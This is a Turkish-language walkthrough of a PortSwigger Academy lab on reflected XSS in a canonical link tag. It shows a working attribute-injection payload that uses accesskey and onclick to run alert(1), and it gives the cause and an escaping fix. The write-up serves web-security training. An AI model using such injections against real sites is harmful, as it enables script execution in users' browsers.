---
title: "Reflected XSS in canonical link tag"
short_title: "Reflected XSS · canonical link"
slug: reflected-xss-canonical-link
order: 20
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/contexts/lab-canonical-link-tag"
category: "Cross-Site Scripting"
difficulty: "Practitioner"
tags: [xss, reflected-xss, link-tag, accesskey, owasp-a03]
description: "Canonical link etiketinin href özniteliğine yansıtılan URL parametreleri ile accesskey ve onclick enjekte edilerek XSS tetikleniyor."
tldr:
  vuln: "Canonical `<link>` etiketine yansıtılan URL'de öznitelik enjeksiyonu"
  impact: "Kullanıcı erişim tuşuna bastığında keyfi JavaScript çalıştırma"
  root_cause: "URL sorgu dizesinin `<link>` etiketinin `href` özniteliğine kodlanmadan yazılması"
  fix: "Canonical URL oluşturulurken özel karakterlerin HTML kodlanması veya sabit URL kullanımı"
---

## Senaryo

Uygulama her sayfada bir canonical `<link>` etiketi oluşturuyor ve bu etiketin `href` özniteliğine mevcut URL'yi yansıtıyor. Hedef, `alert()` çağıran bir XSS saldırısı gerçekleştirmek.

## Keşif

Sayfa kaynağında canonical etiket şöyle görünüyor:

```html
<link rel="canonical" href="https://<lab-id>.web-security-academy.net/" />
```

URL'e bir sorgu parametresi eklendiğinde değerin doğrudan `href`'e yansıdığı görülür:

```http
GET /?test=deneme HTTP/2
```

```html
<link rel="canonical" href="https://<lab-id>.web-security-academy.net/?test=deneme" />
```

## Analiz

`<link>` etiketi `<head>` bölümünde yer alır ve kullanıcıya görünmez. Açılı ayraçlar (`<`, `>`) kodlandığından yeni etiket enjekte edilemez. Ancak tek tırnak (`'`) kodlanmıyor; bu da mevcut `href` özniteliğini kapatıp yeni öznitelikler eklemeye olanak tanır.

Test:

```http
GET /?'test HTTP/2
```

```html
<link rel="canonical" href="https://<lab-id>.web-security-academy.net/?'test" />
```

Tek tırnak aynen geçiyor. `href` özniteliği çift tırnak mı tek tırnak mı ile sarılmış, bağlama göre belirlenir. Bu labda öznitelik ayırıcı olarak kullanılan karakter ile payload'ın tırnak türü uyumlu olduğunda öznitelik kapatılabilir.

`<link>` etiketi görünmez olduğundan `onclick` tek başına yetmez; kullanıcının elementi tıklaması gerekir. Ancak `accesskey` özniteliği ile bir klavye kısayolu atanabilir; kullanıcı bu tuşa bastığında `onclick` tetiklenir.

## İstismar

URL'e şu eklenir:

```text
?'accesskey='x'onclick='alert(1)
```

Tam URL:

```text
https://<lab-id>.web-security-academy.net/?'accesskey='x'onclick='alert(1)
```

Oluşan HTML:

```html
<link rel="canonical" href="https://<lab-id>.web-security-academy.net/?'accesskey='x'onclick='alert(1)" />
```

Tarayıcı bunu şöyle ayrıştırır:

- `href` özniteliği `'` ile kapanır.
- `accesskey='x'` — erişim tuşu olarak **X** atanır.
- `onclick='alert(1)'` — tıklama/erişim tuşu olayına JavaScript bağlanır.

Kullanıcı erişim tuşuna bastığında (`Alt+Shift+X` Windows/Linux, `Ctrl+Alt+X` macOS) `alert(1)` çalışır.

> **NOT** Bu XSS kullanıcı etkileşimi (tuş basımı) gerektirdiğinden etkisi sınırlıdır; ancak bir bug bounty programında yine de raporlanabilir bir bulgudur. Bazı programlar etkileşim gerektiren XSS'i daha düşük önem derecesiyle kabul eder.
{: .note }

## Kök neden

Uygulama, isteğin URL'ini canonical `<link>` etiketinin `href` özniteliğine yazarken tırnak ve öznitelik ayırıcı karakterleri kodlamıyor. Bu da `href`'i erken kapatıp isteğe bağlı yeni öznitelikler enjekte etmeye izin veriyor.

## Düzeltme

Canonical URL oluşturulurken girdi HTML bağlamına uygun şekilde kodlanmalı:

```python
from markupsafe import escape
canonical = escape(request.url)
output = f'<link rel="canonical" href="{canonical}" />'
```

Daha iyi bir yaklaşım, canonical URL'i dinamik olarak request URL'inden almak yerine bilinen rotalardan sabit olarak oluşturmaktır:

```python
canonical = url_for('home', _external=True)
```

## Çıkarımlar

- `<link>`, `<meta>` gibi görünmez etiketler de XSS vektörü olabilir; `accesskey` ile kullanıcı etkileşimi tetiklenebilir.
- Öznitelik bağlamında tırnak kodlaması eksikliği, yeni etiket oluşturulamasa bile öznitelik enjeksiyonuna yol açar.
- Canonical URL'ler genellikle gözden kaçan bir yansıma noktasıdır; keşifte `<link>` etiketleri de kontrol edilmeli.
